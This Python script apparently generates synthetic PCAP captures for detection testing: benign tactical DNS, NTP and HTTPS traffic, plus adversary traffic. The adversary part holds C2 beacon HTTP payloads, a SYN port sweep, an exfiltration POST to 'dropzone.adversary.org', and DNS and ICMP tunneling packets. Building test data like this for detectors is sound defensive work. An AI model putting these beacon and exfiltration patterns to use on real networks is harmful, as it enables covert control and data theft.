"""
Synthetic Military Tactical PCAP Generator
Produces authentic benign and adversary network traffic captures for zero-friction
local evaluation, testing, and SOC dashboard replays without root privileges.
"""

from __future__ import annotations

import os
import random
import sys
import time
from pathlib import Path

# Ensure root is in sys.path
sys.path.insert(0, str(Path(__file__).resolve().parent.parent))

from scapy.layers.inet import ICMP, IP, TCP, UDP
from scapy.packet import Raw
from scapy.utils import wrpcap


def generate_normal_traffic_pcap(output_path: str = "samples/normal_traffic.pcap") -> str:
    """Generates synthetic normal tactical military network traffic.
    Includes tactical DNS queries, NTP time sync, HTTPS telemetry, and C4I node pings.
    """
    os.makedirs(os.path.dirname(output_path), exist_ok=True)
    packets = []
    base_time = 1700000000.0

    # 1. DNS Queries & Responses
    t = base_time
    dns_servers = ["10.0.0.1", "10.0.0.2"]
    clients = ["10.10.1.10", "10.10.1.11", "10.10.1.12"]
    queries = ["c4i.command.mil", "satcom.tactical.mil", "drone-relay.mil", "hq.telemetry.mil"]

    for i in range(12):
        client = random.choice(clients)
        server = random.choice(dns_servers)
        query = random.choice(queries)
        sport = random.randint(49152, 65535)

        # DNS Query
        req = IP(src=client, dst=server) / UDP(sport=sport, dport=53) / Raw(load=f"QUERY {query}".encode("utf-8"))
        req.time = t
        packets.append(req)

        # DNS Response (delta 0.015 - 0.040s)
        resp_delay = random.uniform(0.015, 0.040)
        resp = IP(src=server, dst=client) / UDP(sport=53, dport=sport) / Raw(load=f"ANSWER {query} -> 10.10.5.20".encode("utf-8"))
        resp.time = t + resp_delay
        packets.append(resp)

        t += random.uniform(0.5, 2.5)

    # 2. NTP Time Synchronization
    for i in range(6):
        client = random.choice(clients)
        sport = random.randint(49152, 65535)
        ntp_req = IP(src=client, dst="10.0.0.1") / UDP(sport=sport, dport=123) / Raw(load=b"\x1b" + b"\x00" * 47)
        ntp_req.time = t
        packets.append(ntp_req)

        ntp_resp = IP(src="10.0.0.1", dst=client) / UDP(sport=123, dport=sport) / Raw(load=b"\x1c" + b"\x00" * 47)
        ntp_resp.time = t + 0.008
        packets.append(ntp_resp)
        t += random.uniform(2.0, 5.0)

    # 3. Legitimate HTTPS C4I Service Transactions (Full 3-way handshake + encrypted data + teardown)
    for i in range(5):
        client = random.choice(clients)
        server = "10.10.5.20"
        sport = random.randint(50000, 60000)
        seq_c = 1000
        seq_s = 5000

        # SYN
        syn = IP(src=client, dst=server) / TCP(sport=sport, dport=443, flags="S", seq=seq_c)
        syn.time = t
        packets.append(syn)
        t += 0.01

        # SYN-ACK
        seq_c += 1
        syn_ack = IP(src=server, dst=client) / TCP(sport=443, dport=sport, flags="SA", seq=seq_s, ack=seq_c)
        syn_ack.time = t
        packets.append(syn_ack)
        t += 0.01

        # ACK
        seq_s += 1
        ack = IP(src=client, dst=server) / TCP(sport=sport, dport=443, flags="A", seq=seq_c, ack=seq_s)
        ack.time = t
        packets.append(ack)
        t += 0.02

        # Client Data Request (TLS Client Hello / App Data)
        payload_data = b"\x17\x03\x03" + os.urandom(120)  # Standard TLS 1.2/1.3 app data
        c_data = IP(src=client, dst=server) / TCP(sport=sport, dport=443, flags="PA", seq=seq_c, ack=seq_s) / Raw(load=payload_data)
        c_data.time = t
        packets.append(c_data)
        seq_c += len(payload_data)
        t += 0.03

        # Server Response Data
        s_data_load = b"\x17\x03\x03" + os.urandom(350)
        s_data = IP(src=server, dst=client) / TCP(sport=443, dport=sport, flags="PA", seq=seq_s, ack=seq_c) / Raw(load=s_data_load)
        s_data.time = t
        packets.append(s_data)
        seq_s += len(s_data_load)
        t += 0.02

        # Graceful FIN
        fin = IP(src=client, dst=server) / TCP(sport=sport, dport=443, flags="FA", seq=seq_c, ack=seq_s)
        fin.time = t
        packets.append(fin)
        t += 0.01

        fin_ack = IP(src=server, dst=client) / TCP(sport=443, dport=sport, flags="FA", seq=seq_s, ack=seq_c + 1)
        fin_ack.time = t
        packets.append(fin_ack)
        t += random.uniform(1.0, 3.0)

    # Sort packets strictly by timestamp
    packets.sort(key=lambda p: float(p.time))
    wrpcap(output_path, packets)
    print(f"[✓] Generated normal traffic PCAP with {len(packets)} packets at: {output_path}")
    return output_path


def generate_c2_beacon_scan_pcap(output_path: str = "samples/c2_beacon_scan.pcap") -> str:
    """Generates synthetic adversarial network traffic capture containing:
    1. Stealthy periodic C2 beaconing with minimal jitter and signature headers.
    2. Horizontal SYN stealth reconnaissance port sweep across tactical network nodes.
    3. Covert data exfiltration burst with high entropy payload and classified markers.
    """
    os.makedirs(os.path.dirname(output_path), exist_ok=True)
    packets = []
    base_time = 1700001000.0
    t = base_time

    # =========================================================================
    # THREAT 1: Stealthy Periodic C2 Beaconing (MITRE T1071 / T1071.001)
    # Compromised internal tactical terminal (10.10.2.45) beaconing to external adversary C2 (198.51.100.88)
    # Precise 3.0s interval with near-zero jitter (< 0.002s)
    # =========================================================================
    beacon_c2_ip = "198.51.100.88"
    compromised_host = "10.10.2.45"
    c2_sport = 49201

    beacon_payload = (
        b"POST /api/v1/beacon HTTP/1.1\r\n"
        b"Host: c2-tactical-relay.net\r\n"
        b"User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64)\r\n"
        b"Content-Type: application/octet-stream\r\n"
        b"Content-Length: 32\r\n\r\n"
        b"TACTICAL_C2_PING:AGENT_ID=4091A\n"
    )

    beacon_t = t
    for i in range(8):
        # 3.0s periodic interval with micro-jitter (automated botnet heartbeat)
        jitter = random.uniform(-0.002, 0.002)
        cur_t = beacon_t + (i * 3.0) + jitter

        # Client Beacon PING
        pkt_out = (
            IP(src=compromised_host, dst=beacon_c2_ip)
            / TCP(sport=c2_sport, dport=8443, flags="PA", seq=1000 + i * 200, ack=5000 + i * 100)
            / Raw(load=beacon_payload)
        )
        pkt_out.time = cur_t
        packets.append(pkt_out)

        # C2 Controller PONG
        pong_payload = b"HTTP/1.1 200 OK\r\nContent-Length: 16\r\n\r\nSTATUS=ACTIVE_OK"
        pkt_in = (
            IP(src=beacon_c2_ip, dst=compromised_host)
            / TCP(sport=8443, dport=c2_sport, flags="PA", seq=5000 + i * 100, ack=1000 + (i + 1) * 200)
            / Raw(load=pong_payload)
        )
        pkt_in.time = cur_t + 0.045
        packets.append(pkt_in)

    t += 25.0

    # =========================================================================
    # THREAT 2: Stealth Reconnaissance & Port Sweep (MITRE T1046)
    # Rogue actor (192.0.2.140) sweeping critical tactical service ports across military nodes
    # Ports: 22 (SSH), 80 (HTTP), 443 (HTTPS), 445 (SMB), 3389 (RDP), 4444 (Reverse Shell)
    # Only SYN packets sent, 100% SYN flag ratio
    # =========================================================================
    recon_src = "192.0.2.140"
    target_hosts = ["10.10.2.10", "10.10.2.11", "10.10.2.12", "10.10.2.15"]
    target_ports = [22, 80, 443, 445, 3389, 4444]

    scan_t = t
    for thost in target_hosts:
        for tport in target_ports:
            sport = random.randint(40000, 60000)
            syn_scan = IP(src=recon_src, dst=thost) / TCP(sport=sport, dport=tport, flags="S", seq=random.randint(1000, 9999))
            syn_scan.time = scan_t
            packets.append(syn_scan)
            scan_t += random.uniform(0.01, 0.05)  # Rapid automated port sweep

    t = scan_t + 5.0

    # =========================================================================
    # THREAT 3: Covert Data Exfiltration (MITRE T1048 / T1048.003)
    # Exfiltrating tactical operations plan: extreme byte asymmetry, high Shannon entropy, classified marker
    # =========================================================================
    exfil_src = "10.10.2.77"
    exfil_dst = "203.0.113.195"
    exfil_sport = 55123
    exfil_dport = 9001

    exfil_t = t
    # Send large chunked stream with high-entropy bytes and classification banner
    header = (
        b"POST /upload/stream HTTP/1.1\r\n"
        b"Host: dropzone.adversary.org\r\n"
        b"X-Classification: RESTRICTED//CONFIDENTIAL MILITARY INTEL\r\n"
        b"Content-Length: 16384\r\n\r\n"
    )
    exfil_pkt_1 = IP(src=exfil_src, dst=exfil_dst) / TCP(sport=exfil_sport, dport=exfil_dport, flags="PA", seq=20000, ack=10) / Raw(load=header)
    exfil_pkt_1.time = exfil_t
    packets.append(exfil_pkt_1)

    # Exfiltration compressed encrypted blocks (high Shannon entropy ~7.95)
    for chunk_idx in range(12):
        exfil_t += 0.02
        high_entropy_bytes = os.urandom(1400)  # Max MTU payload chunk
        chunk_pkt = (
            IP(src=exfil_src, dst=exfil_dst)
            / TCP(sport=exfil_sport, dport=exfil_dport, flags="PA", seq=20000 + (chunk_idx + 1) * 1400, ack=10)
            / Raw(load=high_entropy_bytes)
        )
        chunk_pkt.time = exfil_t
        packets.append(chunk_pkt)

    t = exfil_t + 2.0

    # =========================================================================
    # THREAT 4: Covert DNS Tunneling Query (MITRE T1071.004)
    # High-entropy encrypted subdomains querying external rogue nameserver
    # =========================================================================
    dns_compromised = "10.10.2.89"
    rogue_dns_srv = "198.51.100.99"
    for d_idx in range(4):
        t += 0.5
        subdomain = f"exfil.chunk{d_idx}.a7f92b4c8e1.c4i-intel.adversary.net"
        dns_tunnel_pkt = (
            IP(src=dns_compromised, dst=rogue_dns_srv)
            / UDP(sport=53120 + d_idx, dport=53)
            / Raw(load=f"QUERY {subdomain}".encode("utf-8"))
        )
        dns_tunnel_pkt.time = t
        packets.append(dns_tunnel_pkt)

    # =========================================================================
    # THREAT 5: Covert ICMP Echo Data Tunnel (MITRE T1048.003)
    # Deep packet encapsulation inside ICMP echo request payloads
    # =========================================================================
    for icmp_idx in range(3):
        t += 0.3
        icmp_payload = b"TUNNEL_DATA:CLASSIFIED_TACTICAL_COORDINATES:LAT=34.0837:LON=74.7973"
        icmp_pkt = (
            IP(src="10.10.2.91", dst="203.0.113.200")
            / ICMP(type=8, code=0)
            / Raw(load=icmp_payload)
        )
        icmp_pkt.time = t
        packets.append(icmp_pkt)

    # Sort all packets strictly by timestamp
    packets.sort(key=lambda p: float(p.time))
    wrpcap(output_path, packets)
    print(f"[✓] Generated adversarial attack PCAP with {len(packets)} packets at: {output_path}")
    return output_path


if __name__ == "__main__":
    generate_normal_traffic_pcap("samples/normal_traffic.pcap")
    generate_c2_beacon_scan_pcap("samples/c2_beacon_scan.pcap")
